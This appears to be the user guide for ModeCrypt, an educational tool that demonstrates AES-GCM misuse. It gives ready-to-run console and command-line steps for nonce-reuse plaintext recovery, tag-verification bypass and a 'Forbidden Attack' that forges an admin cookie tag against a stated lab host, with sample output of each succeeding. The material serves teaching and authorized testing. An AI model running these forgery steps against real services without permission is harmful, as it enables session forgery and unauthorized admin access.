# ModeCrypt — GCM Tool: Start Here

This guide explains the GCM demonstrations in ModeCrypt. You do **not** need to
read the source code to use them.

---

## 1. What GCM is, and what can go wrong

GCM (**Galois/Counter Mode**) is **authenticated encryption**. It encrypts with
CTR mode and also produces an authentication **tag** that detects tampering.

Used correctly, GCM is strong:

- no padding oracle (there is no padding),
- flipping ciphertext bits fails the tag check,
- guessing a 128-bit tag is not practical,
- the AES key is not recoverable.

It breaks when it is **misused**:

| Mistake | What an attacker can do |
|---|---|
| Same nonce reused with the same key | Recover keystream, decrypt other messages, and forge tags |
| Tag not verified, or only partly verified | Accept modified ciphertext or tags |
| Truncated tag (e.g. 16-bit) | Brute-force the missing tag bits |
| No replay protection | Re-send a valid captured message |

ModeCrypt demonstrates these with three actions:

1. **Authentication analysis** — does the endpoint really verify the tag?
2. **Nonce reuse** — detect repeated nonces and recover plaintext.
3. **Forbidden Attack** — recover the GHASH key `H` and forge a valid tag.

---

## 2. What you need

- Python **3.10 or newer**
- A terminal
- No `pip install` — the GCM code uses only the Python standard library

The default `gcm-oracle.json` points at the authorized live lab at
`https://shadsyn.tech/crypto-lab/`. It:

- reuses one nonce for every encryption,
- compares only the first two bytes of the tag,
- grants admin access when the decrypted cookie contains `{"admin":1}`.

---

## 3. Quick start with the live lab

Start the web console in the `ModeCrypt` folder:

```bash
./run_web.sh
```

The homepage opens at `http://127.0.0.1:8000/`. Click **Open GCM**.

In the GCM console:

1. Tick **I have permission to test this target.**
2. Keep **Sample 1** as `user=guest;role` and click **Fetch from target**.
3. Change **Sample 2** to `user=admin;role` and click **Fetch from target**.
4. For **Known plaintext**, choose `Sample 1` and enter `user=guest;role`.
5. Click **Check authentication**, then **Nonce reuse**, then **Forge tag**.
6. For **Verify URL**, keep `https://shadsyn.tech/crypto-lab/dashboard` and
   the marker `Admin Vault`.

### Optional local fallback

The local lab is still available:

```bash
./run_gcm_lab.sh          # serves http://127.0.0.1:8070/
```

For the local lab use `gcm-oracle-local.json` and the verify URL
`http://127.0.0.1:8070/gcm/dashboard`.

---

## 4. The same steps on the command line

```bash
export PYTHONPATH=src

# 1. Collect two samples with the same nonce.
python3 -m modecrypt.main gcm sample gcm-oracle.json \
  --msg 'user=guest;role' --msg 'user=admin;role' --authorized > samples.json

# 2. Check tag verification.
python3 -m modecrypt.main gcm auth gcm-oracle.json \
  --samples samples.json --authorized

# 3. Nonce reuse and plaintext recovery.
python3 -m modecrypt.main gcm nonce-reuse gcm-oracle.json \
  --samples samples.json \
  --known-index 0 --known-plaintext 'user=guest;role' --authorized

# 4. Forbidden Attack: recover H, forge a tag, verify the admin page.
python3 -m modecrypt.main gcm forge gcm-oracle.json \
  --samples samples.json \
  --known-index 0 --known-plaintext 'user=guest;role' \
  --payload '{"admin":1}' \
  --verify-url https://shadsyn.tech/crypto-lab/dashboard \
  --authorized
```

Add `--report gcm-attack-report.json` to any command to save the evidence.

---

## 5. What a successful run looks like

Authentication analysis:

```text
Website    http://127.0.0.1:8070
Item       GCM session token
Mode       GCM
Objective  Determine whether the endpoint verifies GCM authentication tags
Probes     7
Evidence   unmodified sample accepted (HTTP 200)
Evidence   Ciphertext modified: rejected (HTTP 403)
Evidence   Tag modified: accepted (HTTP 200)
Evidence   Tag truncated to 2 bytes: accepted (HTTP 200)
Evidence   authentication bypassed: tag modified, tag truncated to 2 bytes
Outcome    SUCCESS
```

`SUCCESS` here means **the attack worked**: the target is vulnerable.

Nonce reuse:

```text
Evidence   samples 0 and 1 share nonce cafebabefacedbaddecaf888: ...
Evidence   known plaintext of sample 0 recovers sample 1: b'user=admin;role'
Outcome    SUCCESS
```

Forbidden Attack:

```text
Evidence   recovered GHASH key H = fde4fbae4a09e020eff722969f83832b
Evidence   forged ciphertext 28f49545f33c1a7b781953
Evidence   oracle accepted the forged tag
Outcome    SUCCESS
```

If every tampered message is rejected, the authentication result is `FAILED`
(the attack failed, the target is secure). If the target cannot be reached or
gives no usable answer, the result is `UNVERIFIED`.

---

## 6. Testing your own GCM website

The tool talks to a **check endpoint** that answers whether a
nonce/ciphertext/tag is accepted. A minimal contract:

```text
POST /gcm/check
body: {"nonce":"hex", "ciphertext":"hex", "tag":"hex", "aad":"hex"}
200 = accepted
403 = tag failed
400 = malformed
```

Samples (`nonce`, `ciphertext`, `tag`) normally come from your own session. The
nonce is not secret; the key is.

In `gcm-oracle.json` set the endpoint and field names:

```json
{
  "url": "https://your-site.example/gcm/check",
  "method": "POST",
  "encoding": "hex",
  "nonce_field": "nonce",
  "ciphertext_field": "ciphertext",
  "tag_field": "tag",
  "aad_field": "aad",
  "accepted_status": [200]
}
```

The web console lets you edit the same values without touching the file.

Only test a site you own or have explicit written permission to assess.

---

## 7. Limits

- The Forbidden Attack currently supports one-block ciphertexts (up to 16
  bytes) with identical AAD.
- Plaintext recovery needs one known plaintext for a message that shares a
  nonce with another.
- Nonce reuse must actually happen; with unique nonces GCM is not broken.
- The pure-Python AES is for education, not production.

---

## 8. Troubleshooting

| Problem | Fix |
|---|---|
| `Connection refused` | Start the lab: `./run_gcm_lab.sh` |
| `authorized=True is required` | Add `--authorized` (CLI) or tick the checkbox (web) |
| `tag equations do not agree` | Samples must share a nonce, AAD and length |
| `ciphertexts are identical` | Encrypt two different messages |
| `a known plaintext is required` | Set `--known-index` and `--known-plaintext` |
| `Command not found: python3` | Install Python 3.10+ or try `python` |

---

## 9. Authorized use only

This tool is for education and authorized security testing. Only run it
against systems you own or have explicit written permission to test. The GCM
HTTP adapter refuses to send requests unless `authorized=True` is passed.
